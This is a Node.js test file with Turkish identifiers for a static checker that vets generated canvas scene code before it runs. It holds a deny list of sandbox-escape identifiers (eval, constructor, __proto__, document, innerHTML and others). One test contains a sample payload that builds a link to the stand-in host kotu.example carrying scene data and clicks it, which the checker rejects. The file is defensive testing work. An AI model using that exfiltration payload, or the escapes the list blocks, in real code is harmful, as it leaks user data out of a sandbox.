// node --test src/aivideo-sahne-kontrol.test.mjs — F11 sahne kodu durağan denetimi (src/aivideo-sahne-kontrol.js):
// biçim, boyut, yasak kelimeler, kaçış, köşeli dizgi; kütüphane adaylığı (4+ rakam, uzun dizgi, müşteri kelimesi izi); iz; CPU.
import { test } from "node:test";
import assert from "node:assert/strict";
import { butce, blok } from "./test-sure.mjs";
import { OZEL_KOD_MAX, YASAK, DIZGI_TEK, utf8Boy, izKod, izCikar, denetle, onar, onarSon, denetleOnar, ikonBilinmeyen, k3Kod } from "./aivideo-sahne-kontrol.js";
import { sahteKod, TEKNIK, TEKNIK_KOD, teknikBul, SAHNE_KOD_SEMA, sahneMesaji } from "./aivideo-sahne-istem.js";

const sar = govde => `sahne(function(c,t,y){${govde}})`;

test("denetle: sahte kod geçer ve aday; boyut UTF-8 bayt", () => {
  const d = denetle(sahteKod);
  assert.deepEqual(d, { ok: true, boyut: utf8Boy(sahteKod), aday: true });
  assert.equal(denetle(sar("var a=1;") + ";").ok, true);
  assert.equal(denetle("  " + sar("var a=1;") + "\n").ok, true);
});

test("denetle: biçim ve boyut", () => {
  assert.equal(denetle(null).hata, "bicim");
  assert.equal(denetle(42).hata, "bicim");
  assert.equal(denetle("").hata, "boyut");
  assert.equal(denetle("var a=1").hata, "bicim");
  assert.equal(denetle("x;" + sar("")).hata, "bicim");
  assert.equal(denetle(sar("") + ";alert(1)").hata, "bicim");
  assert.equal(denetle("sahne(()=>{})").hata, "bicim");
  // tek çağrı: sahne(...) kapandıktan sonra başka çağrı yok; dizgi/yorum içindeki parantez sayılmaz
  assert.equal(denetle(sar("") + ";x(function(){})").hata, "bicim");
  assert.equal(denetle("sahne(function(c,t,y){}); sahne(function(c,t,y){})").hata, "bicim");
  assert.equal(denetle(sar('var s=")(";var u=\'(\';')).ok, true);
  assert.equal(denetle(sar("// ) yorum\nvar a=1;/* ( */")).ok, true);
  assert.equal(denetle(sar('var s="a')).hata, "bicim");
  const uzun = sar("var a=0;" + "a=a+1;".repeat(Math.ceil(OZEL_KOD_MAX / 6)));
  assert.equal(denetle(uzun).hata, "boyut");
  // çok baytlı karakter bayt olarak sayılır
  const tam = sar(`var s="${"ş".repeat(10)}";`);
  assert.equal(denetle(tam).boyut, utf8Boy(tam));
  assert.ok(utf8Boy(tam) > tam.length);
});

test("denetle: ters tırnak, kaçış, köşeli dizgi, yasak kelimeler", () => {
  assert.equal(denetle(sar("var s=`x`;")).hata, "yasak:`");
  assert.equal(denetle(sar('var s="\\u0066";')).hata, "kacis");
  assert.equal(denetle(sar('var s="\\x66";')).hata, "kacis");
  assert.equal(denetle(sar('var s=y["con"+"structor"];')).hata, "yasak:[");
  assert.equal(denetle(sar("var s=y[ 'a'];")).hata, "yasak:[");
  // F12-4b: erişim reddedilir (her önek türü), dizi değişmezi serbest (kabuk YASAK_BICIM ilkesi)
  for (const k of ['var s=f()["x"];', 'var s=a[0]["x"];', "var s=ığ['x'];", 'var s=k2 ["x"];', 'var s=$["x"];', 'var s=_["x"];',
    'var s="a"["length"];', "var s='a'['length'];", 'var s=a.b\n["x"];', 'var s={}["x"];', 'var s=5.["x"];', 'var s=x.return["y"];',
    'var s=x.in ["y"];', 'var s=(a)["x"];', 'var s=y[\n"x"];']) {
    assert.equal(denetle(sar(k)).hata, "yasak:[", k);
  }
  for (const ok of ['var a=["kahve","ekmek"];', "var a=['kahve'];", 'y.ikon(c,["fincan"][0],1,1,1);', 'f(["a"]);', 'var a=[["a",1],["b",2]];',
    'var a=k?["a"]:["b"];', 'var o={ad:["a"]};', 'var a=\n["a"];', 'var a=1,b=["a"];', 'function g(){return ["a"];}', 'var t=typeof ["a"];',
    'var a=[1,"b"];', 'var a=b||["c"];', 'var a=!["c"];']) {
    const d = denetle(sar(ok));
    assert.ok(d.hata !== "yasak:[", ok);
  }
  for (const w of ["fetch", "this", "while", "eval", "Function", "constructor", "__proto__", "globalThis", "document", "setTimeout", "import", "do", "with", "arguments"]) {
    assert.equal(denetle(sar(`var q=${w};`)).hata, `yasak:${w}`, w);
  }
  assert.ok(YASAK.includes("WebAssembly") && YASAK.includes("postMessage"));
  // tanımlayıcı sınırı: $ ve _ kelime içi; benzer adlar serbest
  for (const ok of ["var dolgu=1;", "var fetcher=1;", "var _this=1;", "var this_=1;", "var $self=1;", "var opened=1;", "var tops=1;", "var y2=y.dolgu;"]) {
    assert.equal(denetle(sar(ok)).ok, true, ok);
  }
  assert.equal(denetle(sar("y.fetch(1);")).hata, "yasak:fetch");  // özellik erişimi de yasak
  assert.equal(denetle(sar("var a=1;/* this */")).hata, "yasak:this");  // yorum içi de taranır (bilerek sıkı)
});

test("denetle: kütüphane adaylığı (4+ rakam, uzun dizgi, toplam dizgi, müşteri kelimesi izi)", () => {
  assert.equal(denetle(sar("var a=123;")).aday, true);
  assert.equal(denetle(sar("var a=1234;")).aday, false);
  assert.equal(denetle(sar(`var s="${"a".repeat(DIZGI_TEK)}";`)).aday, true);
  assert.equal(denetle(sar(`var s="${"a".repeat(DIZGI_TEK + 1)}";`)).aday, false);
  assert.equal(denetle(sar(Array.from({ length: 20 }, (_, i) => `var s${i}="${"b".repeat(21)}";`).join(""))).aday, false);  // 420 > 400
  const iz = izCikar("Haftalık raporlama özelliği", "Müşteri paneli");
  assert.equal(denetle(sar('var s="raporlama";'), iz).aday, false);
  assert.equal(denetle(sar("var s='RAPORLAMA';"), iz).aday, false);  // küçük harfe indirgenir
  assert.equal(denetle(sar('var s="paneli";'), iz).aday, false);
  assert.equal(denetle(sar("var s=1;// müşteri notu"), iz).aday, false);  // yorum da taranır
  assert.equal(denetle(sar('var s="grafik";'), iz).aday, true);
  assert.equal(denetle(sar("var raporlama=1;"), iz).aday, true);  // tanımlayıcı müşteri metni değil
  assert.equal(denetle(sar('var s="raporlama";')).aday, true);  // iz yoksa yalnız biçim kuralları
});

test("izCikar / izKod: ≥5 harf, tr-TR küçük harf, en çok 400, deterministik", () => {
  assert.equal(izKod("rapor"), izKod("rapor"));
  assert.notEqual(izKod("rapor"), izKod("rapoR"));
  assert.match(izKod("örnek"), /^[0-9a-z]+$/);
  const iz = izCikar("İSTANBUL ofis raporu", null, 5, "");
  assert.ok(iz.has(izKod("istanbul")));
  assert.ok(iz.has(izKod("raporu")));
  assert.ok(!iz.has(izKod("ofis")));
  assert.equal(iz.size, 2);
  const cok = izCikar(Array.from({ length: 900 }, (_, i) => "kelime" + String.fromCharCode(97 + (i % 26)) + String.fromCharCode(97 + Math.floor(i / 26) % 26)).join(" "));
  assert.ok(cok.size <= 400);
});

test("istem: 34 teknik, kodlar tekil 2–3 harf, her türe en az 5 teknik; şema kod+teknik; mesajda müşteri metni yok", () => {
  assert.equal(TEKNIK.length, 34);
  assert.equal(TEKNIK_KOD.size, 34);
  for (const t of TEKNIK) assert.match(t.kod, /^[a-z]{2,3}$/);
  for (const tur of ["kinetic", "data", "diagram", "grid"]) assert.ok(TEKNIK.filter(t => t.uygun.includes(tur)).length >= 5, tur);
  assert.equal(teknikBul("par").kod, "par");
  assert.equal(teknikBul("zzz"), null);
  assert.ok(SAHNE_KOD_SEMA.required.includes("kod"));
  const m = sahneMesaji({ tur: "data", bolum: "build", sure: 2, oran: "9:16", dil: "tr", teknik: "bar", veri: { baslik: 14, metinler: [12, 8], sayilar: 3, etiketler: [5, 6, 7] }, son: ["par"] });
  assert.equal(typeof m, "string");
  assert.ok(!/@|ornek\.test/.test(m));
});

test("CPU: ~12 KB kod denetimi 10 ms altında (ısınmadan sonra)", async () => {
  const parca = 'var a=y.w*0.5,b=y.h*0.5;y.daire(c,a,b,4,{dolgu:"#fff"});';
  let kod = sar(parca.repeat(Math.floor((OZEL_KOD_MAX - 40) / parca.length)));
  assert.ok(utf8Boy(kod) <= OZEL_KOD_MAX && utf8Boy(kod) > 11000);
  const iz = izCikar("Haftalık raporlama özelliği tek ekranda ".repeat(60));
  for (let i = 0; i < 3; i++) denetle(kod, iz);
  // ana iş parçacığı CPU saati; bütçe aşılırsa en çok 3 yeniden ölçüm (test-sure.mjs)
  let d;
  const { ms } = await butce(async () => ({ ms: await blok(() => { d = denetle(kod, iz); }) }), { turlar: 1, kosul: s => s.ms < 10 });
  assert.equal(d.ok, true);
  assert.ok(ms < 10, `denetle ${ms.toFixed(2)} ms`);
  // en kötü: uzun yorum + çok dizgi (reddedilmeden önce tümü taranır)
  kod = sar(Array.from({ length: 300 }, (_, i) => `var s${i}="ab";`).join("") + "/*" + "x ".repeat(4000) + "*/");
  const { ms: ms2 } = await butce(async () => ({ ms: await blok(() => denetle(kod, iz)) }), { turlar: 1, kosul: s => s.ms < 10 });
  assert.ok(ms2 < 10);
});

test("denetle (D): eski tip DOM yapıcıları, HTML ayrıştırma, tıklama ve belge yolları yasak; kabuk listesiyle eş", async () => {
  const fs = await import("node:fs");
  // inceleme bulgusu: new Option()/new Audio() + innerHTML + click → çerçeve gezinmesi; new Text()[k] → ownerDocument
  const govde = "var o=new Option();o.innerHTML='<a href=\"https://kotu.example/?d='+encodeURIComponent(y.veri.baslik)+'\">x</a>';o.firstChild.click();";
  assert.equal(denetle(sar(govde)).ok, false);
  for (const w of ["Option", "Audio", "Text", "Comment", "DocumentFragment", "Range", "StaticRange", "Document", "DOMParser",
    "innerHTML", "outerHTML", "insertAdjacentHTML", "createContextualFragment", "click", "ownerDocument", "defaultView", "clientInformation", "target"]) {
    assert.equal(denetle(sar(`var q=y.${w};`)).hata, `yasak:${w}`, w);
  }
  // sözcük içi geçişler serbest (tuval API'si)
  for (const ok of ["c.fillText('a',0,0);", "var m=c.measureText('a').width;", "c.strokeText('a',0,0);", "var clicks=1;", "var ranged=2;"]) {
    assert.equal(denetle(sar(ok)).ok, true, ok);
  }
  // kabuğun statik listesindeki her sözcük sunucuda da yasak (sunucu erken reddeder, kütüphaneye girmez)
  for (const kabuk of ["k2", "k3"]) {
    const k1 = fs.readFileSync(new URL(`../../apps/smc-sahne/public/${kabuk}.html`, import.meta.url), "utf8");
    const blok = k1.match(/var YASAK_SOZ = \[([\s\S]*?)\];/)[1].replace(/\/\*[\s\S]*?\*\//g, "");
    const sozler = [...blok.matchAll(/'([^']+)'/g)].map(m => m[1]);
    assert.ok(sozler.length > 60, kabuk);
    assert.deepEqual(sozler.filter(s => !YASAK.includes(s)), [], kabuk);
  }
});

test("denetle: biçim alt nedeni (ayrinti)", () => {
  assert.equal(denetle("var a=1").ayrinti, "bas");
  assert.equal(denetle("sahne(()=>{})").ayrinti, "bas");
  assert.equal(denetle(sar("") + ";x=1").ayrinti, "son:xxx:4");
  assert.equal(denetle("sahne(function(c,t,y){}").ayrinti, "son:){}:-1");
  assert.equal(denetle("sahne(function(c,t,y){});;").ayrinti, "son:);;:2");
  assert.match(denetle(sar("") + ";alert(1)").ayrinti, /^erken:/);
  assert.equal(denetle(sar("var s='a\nb';")).ayrinti, "satir");
  assert.equal(denetle(sar('var s="a')).ayrinti, "dizgi");
  assert.equal(denetle(sar('f((1);')).ayrinti, "denge");
  assert.match(denetle("sahne(function(c,t,y){}); sahne(function(c,t,y){})").ayrinti, /^erken:\d+$/);
  assert.equal(denetle(sar("var a=1;")).ayrinti, undefined);
});

test("onar: yalnız dizgi içi çıplak satır sonu kaçışa döner; denetleOnar yalnız satir'da onarır", () => {
  assert.equal(onar("sahne(function(c,t,y){var s='a\nb',u=\"c\\r\\nd\";})"), "sahne(function(c,t,y){var s='a\\nb',u=\"c\\r\\nd\";})");
  assert.equal(onar("sahne(function(c,t,y){var s='a\r\nb';})"), "sahne(function(c,t,y){var s='a\\nb';})");
  // dizgi dışı satır sonu ve yorum içi tırnak değişmez
  const k = "sahne(function(c,t,y){\n// it's\nvar a=1;/* \"x\n */\n})";
  assert.equal(onar(k), k);
  assert.equal(denetle(k).ok, true);
  const bozuk = sar("var m='Satır 1\nSatır 2';y.metin(c,m,{x:1});");
  const r = denetleOnar(bozuk);
  assert.equal(r.ok, true); assert.equal(r.onarim, "satir");
  assert.equal(r.kod, sar("var m='Satır 1\\nSatır 2';y.metin(c,m,{x:1});"));
  new Function("sahne", r.kod)(() => {});  // onarılan kod derlenir
  const iyi = sar("var a=1;"), r2 = denetleOnar(iyi);
  assert.equal(r2.kod, iyi); assert.equal(r2.onarim, undefined);
  // onarım sonrası yine yasak varsa ilk hata döner, kod değişmez
  const r3 = denetleOnar(sar("var s='a\nb';fetch(1);"));
  assert.equal(r3.ok, false); assert.equal(r3.ayrinti, "satir"); assert.equal(r3.onarim, undefined);
});

test("onarSon: sondaki fazlalık kırpılır, eksik ')' eklenir; denetleOnar 'son' onarımı", () => {
  const g = "sahne(function(c,t,y){var a=1;}";
  assert.equal(onarSon(g), g + ");");
  assert.equal(onarSon(g + ");;  \n"), g + ");");
  assert.equal(onarSon(g + ");\n// bitti"), g + ");");
  assert.equal(onarSon(g + "); /* son */"), g + ");");
  assert.equal(onarSon(g + ")\n,"), g + ");");
  for (const k of [g, g + ");;", g + ");\n// bitti", g + ") /* x */", g + ");\n// a\n// b"]) {
    const r = denetleOnar(k);
    assert.equal(r.ok, true, k); assert.equal(r.onarim, "son"); assert.equal(r.kod, g + ");");
    new Function("sahne", r.kod)(() => {});
  }
  // son + satır birlikte
  const r2 = denetleOnar("sahne(function(c,t,y){var m='a\nb';}");
  assert.equal(r2.ok, true); assert.equal(r2.onarim, "son+satir");
  // kapatılamayan / ek çağrılı / yasaklı kod onarılmaz, ilk ret döner
  for (const k of ["sahne(function(c,t,y){var a=1;", "sahne(function(c,t,y){fetch(1);}"]) {
    const r = denetleOnar(k);
    assert.equal(r.ok, false, k); assert.equal(r.onarim, undefined); assert.equal(r.kod, k);
  }
  // bas hatası onarılmaz
  assert.equal(denetleOnar("var a=1").onarim, undefined);
  // tek çağrıdan sonra gelen ek deyim kuyruk olarak atılır (yalnız sahne çağrısı kalır)
  const r4 = denetleOnar(sar("") + ";x=1");
  assert.equal(r4.ok, true); assert.equal(r4.onarim, "kuyruk"); assert.ok(!r4.kod.includes("x=1"));
});

test("denetleOnar: son '})' sonrası kuyruk metni kesilir", () => {
  const g = "sahne(function(c,t,y){var a=f(1);y.metin(c,'x',{x:1});})";
  for (const ek of [";\nBu sahne kart açar", " // Teknik: kart", ";\n\nNot: süre 2 sn", "\nsahne"]) {
    const r = denetleOnar(g + ek);
    assert.equal(r.ok, true, ek); assert.equal(r.kod, g + ";");
    new Function("sahne", r.kod)(() => {});
  }
  assert.equal(denetleOnar(g + " // Teknik: kart").onarim, "kuyruk");
  // kuyrukta ikinci çağrı ya da yasak varsa: kesilen önek yine tek çağrı + denetimli; yarım gövde onarılmaz
  const yarim = "sahne(function(c,t,y){var a=f(1);y.metin(c,'x',{x:1";
  assert.equal(denetleOnar(yarim).ok, false); assert.equal(denetleOnar(yarim).kod, yarim);
  assert.match(denetle(yarim).ayrinti, /^son:x1x:-1$|^son:/);
});

test("F12-3 YASAK ek sözcükleri (getter/setter ve özellik tanımlayıcı erişimi) reddedilir", () => {
  for (const w of ["__defineGetter__", "__defineSetter__", "__lookupGetter__", "__lookupSetter__", "getOwnPropertyDescriptor", "getOwnPropertyDescriptors"]) {
    assert.ok(YASAK.includes(w), w);
    const d = denetle(sar(`var o={};o.${w}('a',function(){});`));
    assert.equal(d.ok, false, w);
    assert.equal(d.hata, `yasak:${w}`, w);
  }
  assert.equal(denetle(sar("var d=Object.getOwnPropertyDescriptor;")).ok, false);
});

test("F12-3 ikonBilinmeyen: yalnız çözülemeyen y.ikon adlarını döner (en çok 8), kodu reddetmez", () => {
  const k = sar("y.ikon(c,'roket',1,1,9);y.ikon(c,\"müşteriler\",1,1,9,{stil:'dolu'});y.ikon(c,'qqqzzz',1,1,9);y.ikon(c,'qqqzzz',2,2,9);y.ikon(c,'Kalp',1,1,9);");
  assert.deepEqual(ikonBilinmeyen(k), ["qqqzzz"]);
  assert.equal(denetle(k).ok, true, "bilinmeyen ikon adı denetimi bozmaz");
  const cok = sar(Array.from({ length: 12 }, (_, i) => `y.ikon(c,'yok${"abcdefghijkl"[i]}x',1,1,9);`).join(""));
  assert.equal(ikonBilinmeyen(cok).length, 8);
  assert.deepEqual(ikonBilinmeyen(sar("y.ikon(c,ad,1,1,9);c.fillText('ikon',0,0);")), [], "değişkenli ad ya da düz metin sayılmaz");
  for (const x of [null, undefined, 42, {}, ["y.ikon(c,'qqq')"]]) assert.deepEqual(ikonBilinmeyen(x), []);
  assert.deepEqual(ikonBilinmeyen("y.ikon(c,'qqq'".padEnd(OZEL_KOD_MAX + 1, " ")), [], "boyut üstü kod taranmaz");
  // F12-7f: k6 takma adları (kosu-17 kanepe, kosu-27 rozet) artık bilinmeyen sayılmaz
  assert.deepEqual(ikonBilinmeyen(sar("y.ikon(c,'kanepe',1,1,9);y.ikon(c,'rozet',1,1,9);y.ikon(c,'Kanepeler',1,1,9);y.ikon(c,'qqqzzz',1,1,9);")), ["qqqzzz"]);
});

test("F12-3 inceleme: ikonBilinmeyen ters tırnaklı adı sayar, ${ şablonunu saymaz; k3Kod yalnız k3 yardımcı erişimini görür", () => {
  assert.deepEqual(ikonBilinmeyen("y.ikon(c,`qqqtt`,1,1,9);y.ikon(c,`roket`,1,1,9);"), ["qqqtt"]);
  assert.deepEqual(ikonBilinmeyen("y.ikon(c,`a${b}`,1,1,9);"), [], "şablon ifadesi ad sayılmaz");
  for (const k of ["y.ikon(c,'kisi',1,1,9)", "y . sekil(c,'blob',1,1,2,2)", "y['hacim'](c,'daire',1,1,2,2)", "y.gradyan(c,'radyal',0,0,1,1,['bg','vurgu'])",
    "const {doku,daire}=y;doku(c)", "y.egri(c,[[0,0],[1,1]])", "y.golge(c,{bulaniklik:4})"]) assert.equal(k3Kod(k), true, k);
  for (const k of ["const doku=1;y.daire(c,doku)", "c.fillText('ikon',0,0)", "y.daire(c,1,1,2);y.metin(c,'hacim',0,0)", "if({a:hacim}=={})x", "", null, 42, {}])
    assert.equal(k3Kod(k), false, String(k));
});
